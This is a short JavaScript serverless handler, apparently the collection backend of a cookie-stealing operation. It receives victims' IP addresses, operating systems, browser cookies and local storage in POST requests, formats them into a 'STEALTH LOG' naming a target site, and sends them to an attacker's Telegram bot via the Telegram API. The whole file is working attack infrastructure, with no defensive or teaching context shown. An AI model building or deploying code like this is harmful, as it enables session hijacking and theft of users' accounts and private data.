export default async function handler(req, res) {
    if (req.method !== 'POST') {
        return res.status(405).json({ error: 'Method not allowed' });
    }

    try {
        const { ip, platform, cookies, storage } = req.body;
        
        // Vercel Settings se variables uthana
        const BOT_TOKEN = process.env.BOT_TOKEN;
        const CHAT_ID = process.env.CHAT_ID;

        const message = `
🚀 **C9_UZAIR STEALTH LOG** 🚀
━━━━━━━━━━━━━━━━━━━━
🎯 **Target:** alanorunnywins.com
👤 **IP:** ${ip}
💻 **OS:** ${platform}
🍪 **Cookies:** \`${cookies}\`
📁 **Storage:** \`${storage.substring(0, 1000)}...\`
━━━━━━━━━━━━━━━━━━━━
        `;

        // Telegram API Call
        await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CHAT_ID,
                text: message,
                parse_mode: 'Markdown'
            })
        });

        return res.status(200).json({ success: true });
    } catch (error) {
        return res.status(500).json({ error: 'Internal Server Error' });
    }
}
